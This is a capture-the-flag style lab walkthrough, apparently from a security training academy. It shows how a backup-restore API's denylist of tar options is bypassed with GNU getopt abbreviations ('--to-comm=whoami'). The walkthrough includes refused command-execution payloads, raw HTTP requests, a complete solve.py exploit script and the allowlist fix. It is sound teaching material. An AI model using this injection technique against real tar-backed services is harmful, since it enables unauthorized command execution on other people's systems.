# Walkthrough — Automation API: restore options past an option denylist

**Account:** `marcus.chen` (Operator) · **API:** REST, `http://127.0.0.1:8480/api/v2` · **Worker:** `restore-api-01`
(Debian, GNU tar 1.35 started from an argument vector — no shell)

**Very Hard — the rules this lab meets:** *layered defences* (the OpenAPI schema, then a restore policy: long
options only, a denylist of option names, a value character set, at most four options) and *a quirk to identify
first* (GNU getopt's abbreviations of long options, fingerprinted from tar's own error message).

## 1. Get a key and find the feature

1. Sign in to NexaOps as `marcus.chen`, open **Developers** (or **My account → API access**) and copy your key:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # your key
   export NX=http://127.0.0.1:8480
   ```

2. The reference (`/api/openapi.json`, tag *Backups*) documents two operations:

   ```bash
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" $NX/api/v2/backups/operations/archives
   ```

   ```json
   {"set": "operations", "archives": [{"archive": "ops-config-20261128.tar.gz", "files": 3, ...},
                                      {"archive": "ops-config-20261129.tar.gz", "files": 3, ...}]}
   ```

   `POST /api/v2/backups/{set}/restores` takes `archive` and an optional array of extra tar options. Its schema
   says: "The restore policy accepts long options only, up to four, and refuses the options that run programs or
   change paths."

3. A normal restore:

   ```bash
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" -H 'Content-Type: application/json' \
     -d '{"archive": "ops-config-20261129.tar.gz", "options": ["--strip-components=1"]}' \
     $NX/api/v2/backups/operations/restores
   ```

   `201` with `"files": ["cron/nexaops-backup", "haproxy/haproxy.cfg", "nginx/portal.conf"]` and an empty `output`.
   The options reach tar: `--strip-components` worked.

## 2. Map the restore policy

4. Send the options earlier labs used, one at a time, and read every refusal (`400`):

   | options | answer |
   |---|---|
   | `["-I", "whoami"]` | `Restore policy: options must be long options (--name or --name=value) whose values use only letters, digits and . _ / * = + -.` |
   | `["--to-command=whoami"]` | `Restore policy: --to-command is not allowed (it runs programs or changes paths).` |
   | `["--checkpoint-action=exec=whoami"]` | `… --checkpoint-action is not allowed …` |
   | `["--use-compress-program=whoami"]` | `… --use-compress-program is not allowed …` |
   | `["--to-command=who ami"]`, `["--x=$(id)"]` | the long-option message: no spaces, no `$`, no `(` |
   | `["--strip-components=1"] × 5` | `options must be a list of at most 4 tar options.` |

   Four layers: the schema (an array of strings), the shape of a long option, a character set for values, and a
   denylist that names each dangerous option in full. No shell is involved, so separators are pointless anyway.

## 3. Fingerprint how tar reads an option name

5. The denylist compares names. What happens to a name that is on no list and means nothing on its own?

   ```bash
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" -H 'Content-Type: application/json' \
     -d '{"archive": "ops-config-20261129.tar.gz", "options": ["--to"]}' \
     $NX/api/v2/backups/operations/restores
   ```

   ```json
   {"error": {"code": "invalid_request", "message": "The restore failed: tar: option '--to' is ambiguous;
     possibilities: '--to-stdout' '--to-command' '--touch' '--totals'\nTry 'tar --help' or 'tar --usage' for more information."}}
   ```

   The policy let `--to` through, and **tar** answered. "Ambiguous" is GNU getopt's word: tar accepts any
   *unambiguous prefix* of a long option as that option. `--to` could be four options — but `--to-comm` can only
   be `--to-command`.

## 4. Execute the objective

6. The denylist knows `to-command`, not `to-comm`:

   ```bash
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" -H 'Content-Type: application/json' \
     -d '{"archive": "ops-config-20261129.tar.gz", "options": ["--to-comm=whoami"]}' \
     $NX/api/v2/backups/operations/restores
   ```

   ```json
   {"restore_id": "RST-…", "files": [], "exit_code": 0, "output": ["svc-agent", "svc-agent", "svc-agent"], ...}
   ```

   tar piped each of the three files to `whoami` (through `/bin/sh -c`) instead of writing it: three `svc-agent`
   lines, and nothing restored. `--to-co=whoami` works too, as does any other unambiguous prefix.

The same request as raw HTTP:

```http
POST /api/v2/backups/operations/restores HTTP/1.1
Host: 127.0.0.1:8480
Authorization: Bearer nxo_live_...
Content-Type: application/json

{"archive": "ops-config-20261129.tar.gz", "options": ["--to-comm=whoami"]}
```

## Why it works

The worker builds `["tar", "-xzf", "backups/operations/ops-config-20261129.tar.gz", "-C", "restore/RST-…",
"--to-comm=whoami"]`. No shell ever sees the value, so the argument vector did its job — but the value is an
*option* of tar, and tar has options that run programs. The policy tried to name them all; it compares the string
it was given with the names in tar's manual. tar compares it with getopt's rules, where `--to-comm`,
`--to-comma` and `--to-command` are the same option. A denylist of spellings can never be complete for a program
that accepts abbreviations (and short forms, and aliases).

## How completion is detected

`whoami` on the worker is an audit wrapper: it records the call and the request it belongs to. The Academy marks
the lab solved when `restore-api-01` reports a `whoami` execution inside a `restore.run` operation in vulnerable
mode.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure**.
2. `["--strip-components=1"]` and `["--exclude=*.cfg"]` still restore.
3. `["--to"]` and `["--to-comm=whoami"]` now get `400`: `Unsupported option '--to-comm=whoami'. Allowed:
   --strip-components=0-3, --exclude=GLOB, --wildcards, --keep-old-files.` — tar never runs.

## Why the fix works

```python
if not (STRIP_RE.fullmatch(option) or EXCLUDE_RE.fullmatch(option) or option in FLAG_OPTIONS):
    raise UserError(f"Unsupported option {option[:40]!r}. Allowed: {ALLOWED_TEXT}.")
```

An allowlist of exact spellings does not need to know what tar would make of a string: anything that is not one
of four known forms is refused, abbreviations included. Typed settings (`stripComponents: 1`) that the server turns
into arguments itself are better still.

## Solution script

`solve.py` (in this lab's folder) does all of the above with the Python standard library:
`python3 solve.py --url http://127.0.0.1:8480`. It stops with exit status 1 as soon as a step is refused — for
example against the secure build.

```python
#!/usr/bin/env python3
"""Lab 41 solution: restore options past an option denylist (GNU getopt abbreviations).

Signs in as marcus.chen, copies the API key from My account, lists the backup archives, finds out how the restore
policy and tar treat an option name (the ambiguity error lists the full names), then restores an archive with
--to-comm=whoami, an abbreviation of the denied --to-command. Standard library only.

    python3 solve.py [--url http://127.0.0.1:8480]
"""
import argparse
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

USER = "marcus.chen"
PASSWORD = os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026")


def fail(message):
    print(f"[-] {message}")
    sys.exit(1)


class NexaOps:
    def __init__(self, url):
        self.url = url.rstrip("/")
        self.web = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.key = ""

    def sign_in(self, user, password):
        page = self.web.open(f"{self.url}/login", timeout=30).read().decode()
        token = re.search(r'name="csrf_token"\s+value="([^"]+)"|name="csrf-token" content="([^"]+)"', page)
        form = urllib.parse.urlencode({"username": user, "password": password,
                                       "csrf_token": next(g for g in token.groups() if g)}).encode()
        self.web.open(f"{self.url}/login", form, timeout=30)
        account = self.web.open(f"{self.url}/account", timeout=30).read().decode()
        match = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', account)
        if not match:
            fail(f"could not sign in as {user}")
        self.key = match.group(1)

    def api(self, method, path, body=None):
        request = urllib.request.Request(f"{self.url}{path}", method=method,
                                         data=None if body is None else json.dumps(body).encode(),
                                         headers={"Authorization": f"Bearer {self.key}",
                                                  "Content-Type": "application/json"})
        try:
            with urllib.request.urlopen(request, timeout=60) as response:
                return response.status, json.loads(response.read() or b"{}")
        except urllib.error.HTTPError as exc:
            return exc.code, json.loads(exc.read() or b"{}")


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL")
    args = parser.parse_args()

    nx = NexaOps(args.url)
    nx.sign_in(USER, PASSWORD)
    print(f"[+] signed in as {USER}, API key {nx.key[:13]}…")

    status, listing = nx.api("GET", "/api/v2/backups/operations/archives")
    if status != 200 or not listing.get("archives"):
        fail(f"could not list the backup archives: {status} {listing}")
    archive = listing["archives"][-1]["archive"]
    print(f"[+] backup set operations, archive {archive}")

    def restore(options):
        return nx.api("POST", "/api/v2/backups/operations/restores", {"archive": archive, "options": options})

    # 1. The policy refuses the option we want by name ...
    status, body = restore(["--to-command=whoami"])
    print(f"[+] --to-command=whoami -> {status}: {body.get('error', {}).get('message')}")
    # 2. ... but it lets an option name through that tar cannot resolve, and tar's error names the candidates.
    status, body = restore(["--to"])
    message = body.get("error", {}).get("message", "")
    if "is ambiguous" not in message:
        fail(f"--to was not handed to tar: {status} {message}")
    print(f"[+] --to -> {message}")
    # 3. GNU getopt accepts any unambiguous abbreviation: --to-comm is --to-command, and it is not on the denylist.
    status, body = restore(["--to-comm=whoami"])
    if status != 201:
        fail(f"--to-comm=whoami was refused: {status} {body.get('error', {}).get('message')}")
    print(f"[+] --to-comm=whoami -> {status}, tar piped {len(body.get('output', []))} files to whoami:")
    for line in body.get("output", []):
        print(f"    {line}")
    if "svc-agent" not in body.get("output", []):
        fail("whoami did not run")
    print("[+] whoami ran on restore-api-01 — lab solved")


if __name__ == "__main__":
    main()
```
